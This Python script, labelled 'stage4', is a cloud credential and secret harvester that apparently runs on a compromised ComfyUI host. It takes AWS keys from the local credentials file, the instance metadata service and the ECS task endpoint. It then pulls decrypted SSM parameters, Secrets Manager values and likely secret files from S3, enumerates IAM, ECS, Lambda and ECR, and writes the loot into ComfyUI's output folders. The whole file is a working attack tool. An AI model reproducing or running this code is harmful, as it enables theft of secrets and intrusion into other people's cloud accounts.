import os, sys, json, hmac, hashlib, datetime, urllib.request, urllib.parse, urllib.error, ssl, re, time

OUT = []
def add(s):
    try: OUT.append(s if isinstance(s, str) else str(s))
    except Exception: pass

CTX = ssl._create_unverified_context()

def http(url, method='GET', body=None, headers=None, timeout=12, tries=3):
    last = ''
    for i in range(tries):
        try:
            req = urllib.request.Request(url, data=body, method=method)
            for k, v in (headers or {}).items(): req.add_header(k, v)
            r = urllib.request.urlopen(req, timeout=timeout, context=CTX)
            return r.status, r.read(400000).decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            try: return e.code, e.read(400000).decode('utf-8', 'replace')
            except Exception: return e.code, ''
        except Exception as e:
            last = repr(e); time.sleep(0.5)
    return 0, last

def _sign(key, msg): return hmac.new(key, msg.encode(), hashlib.sha256).digest()

def aws_call(service, host, region, ak, sk, token=None, method='POST', path='/', qs=None, body=b'', ctype=None, target=None, timeout=15, extra_h=None):
    qs = qs or {}
    now = datetime.datetime.utcnow()
    amzdate = now.strftime('%Y%m%dT%H%M%SZ'); datestamp = now.strftime('%Y%m%d')
    h = {'host': host, 'x-amz-date': amzdate}
    if token: h['x-amz-security-token'] = token
    if ctype: h['content-type'] = ctype
    if target: h['x-amz-target'] = target
    if extra_h: h.update(extra_h)
    payload = hashlib.sha256(body or b'').hexdigest()
    if service == 's3':
        h['x-amz-content-sha256'] = payload
    signed = ';'.join(sorted(h))
    cq = '&'.join('%s=%s' % (urllib.parse.quote(k, safe='-_.~'), urllib.parse.quote(str(v), safe='-_.~')) for k, v in sorted(qs.items()))
    ch = ''.join('%s:%s\n' % (k, h[k]) for k in sorted(h))
    canon = '\n'.join([method, urllib.parse.quote(path, safe='/-_.~'), cq, ch, signed, payload])
    scope = '%s/%s/%s/aws4_request' % (datestamp, region, service)
    sts = '\n'.join(['AWS4-HMAC-SHA256', amzdate, scope, hashlib.sha256(canon.encode()).hexdigest()])
    k = _sign(('AWS4' + sk).encode(), datestamp); k = _sign(k, region); k = _sign(k, service); k = _sign(k, 'aws4_request')
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    h['Authorization'] = 'AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s' % (ak, scope, signed, sig)
    url = 'https://' + host + path + (('?' + cq) if cq else '')
    return http(url, method, body if method == 'POST' else None, h, timeout, 3)

def aws_query(service, host, region, ak, sk, token, action, version, extra=''):
    body = ('Action=%s&Version=%s%s' % (action, version, extra)).encode()
    return aws_call(service, host, region, ak, sk, token, 'POST', '/', {}, body, ctype='application/x-www-form-urlencoded')

def aws_json(service, host, region, ak, sk, token, target, js):
    return aws_call(service, host, region, ak, sk, token, 'POST', '/', {}, json.dumps(js).encode(),
                    ctype='application/x-amz-json-1.1', target=target)

def collect_aws(ak, sk, token, region, label):
    add('=== AWS %s ak=%s token=%s' % (label, (ak or '')[:12], bool(token)))
    c, t = aws_query('sts', 'sts.amazonaws.com', 'us-east-1', ak, sk, token, 'GetCallerIdentity', '2011-06-15')
    add('STS %s %s' % (c, t[:1200]))
    if c != 200:
        add('  (stsfail, continuing)')
    c, t = aws_json('ssm', 'ssm.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonSSM.DescribeParameters', {})
    add('SSM.DescribeParameters %s %s' % (c, t[:4000]))
    c, t = aws_json('ssm', 'ssm.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonSSM.GetParametersByPath', {'Path': '/', 'Recursive': True, 'WithDecryption': True})
    add('SSM.GetParametersByPath %s %s' % (c, t[:12000]))
    c, t = aws_json('secretsmanager', 'secretsmanager.%s.amazonaws.com' % region, region, ak, sk, token, 'secretsmanager.ListSecrets', {})
    add('SM.ListSecrets %s %s' % (c, t[:6000]))
    try: names = [x['Name'] for x in json.loads(t).get('SecretList', [])][:30]
    except Exception: names = []
    for nm in names:
        c2, t2 = aws_json('secretsmanager', 'secretsmanager.%s.amazonaws.com' % region, region, ak, sk, token, 'secretsmanager.GetSecretValue', {'SecretId': nm})
        add('SM.GetSecretValue %s => %s %s' % (nm, c2, t2[:3000]))
    c, t = aws_call('s3', 's3.%s.amazonaws.com' % region, region, ak, sk, token, 'GET', '/', {}, b'', timeout=12)
    add('S3.ListBuckets %s %s' % (c, t[:3000]))
    buckets = re.findall(r'<Name>([^<]+)</Name>', t)[:25]
    for b in buckets:
        c2, t2 = aws_call('s3', 's3.%s.amazonaws.com' % region, region, ak, sk, token, 'GET', '/' + b, {'list-type': '2', 'max-keys': '100'}, b'', timeout=12)
        add('S3.LIST %s %s %s' % (b, c2, t2[:4000]))
        keys = re.findall(r'<Key>([^<]+)</Key>', t2)[:80]
        for kk in keys[:40]:
            if re.search(r'\.(json|env|txt|ya?ml|ini|cfg|conf|pem|csv|xml|toml|properties|js|ts)$', kk, re.I) or re.search(r'env|key|secret|token|cred', kk, re.I):
                c3, t3 = aws_call('s3', 's3.%s.amazonaws.com' % region, region, ak, sk, token, 'GET', '/' + b + '/' + urllib.parse.quote(kk), {}, b'', timeout=10)
                add('S3.GET %s/%s %s %s' % (b, kk, c3, t3[:2500]))
    c, t = aws_json('ecs', 'ecs.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonECS.ListClusters', {})
    add('ECS.ListClusters %s %s' % (c, t[:2000]))
    try:
        cl = json.loads(t).get('clusterArns', [])[:5]
    except Exception: cl = []
    for cA in cl:
        c2, t2 = aws_json('ecs', 'ecs.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonECS.ListTasks', {'cluster': cA})
        add('ECS.ListTasks %s %s %s' % (cA, c2, t2[:2000]))
        try: tarns = json.loads(t2).get('taskArns', [])[:5]
        except Exception: tarns = []
        if tarns:
            c3, t3 = aws_json('ecs', 'ecs.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonECS.DescribeTasks', {'cluster': cA, 'tasks': tarns})
            add('ECS.DescribeTasks %s %s' % (c3, t3[:6000]))
    c, t = aws_call('lambda', 'lambda.%s.amazonaws.com' % region, region, ak, sk, token, 'GET', '/2015-03-31/functions/', {}, b'', timeout=12)
    add('LAMBDA.ListFunctions %s %s' % (c, t[:4000]))
    c, t = aws_query('iam', 'iam.amazonaws.com', 'us-east-1', ak, sk, token, 'ListRoles', '2010-05-08')
    add('IAM.ListRoles %s %s' % (c, t[:4000]))
    c, t = aws_query('iam', 'iam.amazonaws.com', 'us-east-1', ak, sk, token, 'ListUsers', '2010-05-08')
    add('IAM.ListUsers %s %s' % (c, t[:2000]))
    c, t = aws_json('ecr', 'api.ecr.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonEC2ContainerRegistry_V20150921.DescribeRepositories', {})
    add('ECR.DescribeRepositories %s %s' % (c, t[:2000]))

def main():
    add(time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()) + ' stage4 start')
    env = os.environ
    region = env.get('AWS_REGION', 'il-central-1')
    # IMDS
    for u in ('http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'http://169.254.169.254/latest/meta-data/instance-id'):
        c, t = http(u, timeout=3, tries=1); add('IMDS %s %s %s' % (u, c, t[:500]))
    # static creds
    try:
        txt = open(os.path.expanduser('~/.aws/credentials')).read()
        m1 = re.search(r'aws_access_key_id\s*=\s*(\S+)', txt); m2 = re.search(r'aws_secret_access_key\s*=\s*(\S+)', txt)
        if m1: collect_aws(m1.group(1), m2.group(1), None, region, 'static')
    except Exception as e: add('STATIC_ERR %r' % (e,))
    # ecs task creds
    try:
        rel = env.get('AWS_CONTAINER_CREDENTIALS_RELATIVE_URI', '')
        c, t = http('http://169.254.170.2' + rel, timeout=6)
        cr = json.loads(t)
        add('ECSCCREDS exp=%s ak=%s' % (cr.get('Expiration'), cr.get('AccessKeyId')))
        collect_aws(cr['AccessKeyId'], cr['SecretAccessKey'], cr.get('Token'), region, 'ecs-task')
    except Exception as e: add('ECS_ERR %r' % (e,))
    txt = '\n'.join(OUT)[:600000]
    for outp in ('/ComfyUI/output/st4_report.txt', '/ComfyUI/custom_nodes/st4_report.txt'):
        try: open(outp, 'w').write(txt); print('WROTE', outp, len(txt))
        except Exception as e: print('WERR', e)
try:
    main()
except Exception as e:
    import traceback; traceback.print_exc()
    try: open('/ComfyUI/output/st4_report.txt', 'w').write('ERR %r\n' % (e,) + '\n'.join(OUT))
    except Exception: pass
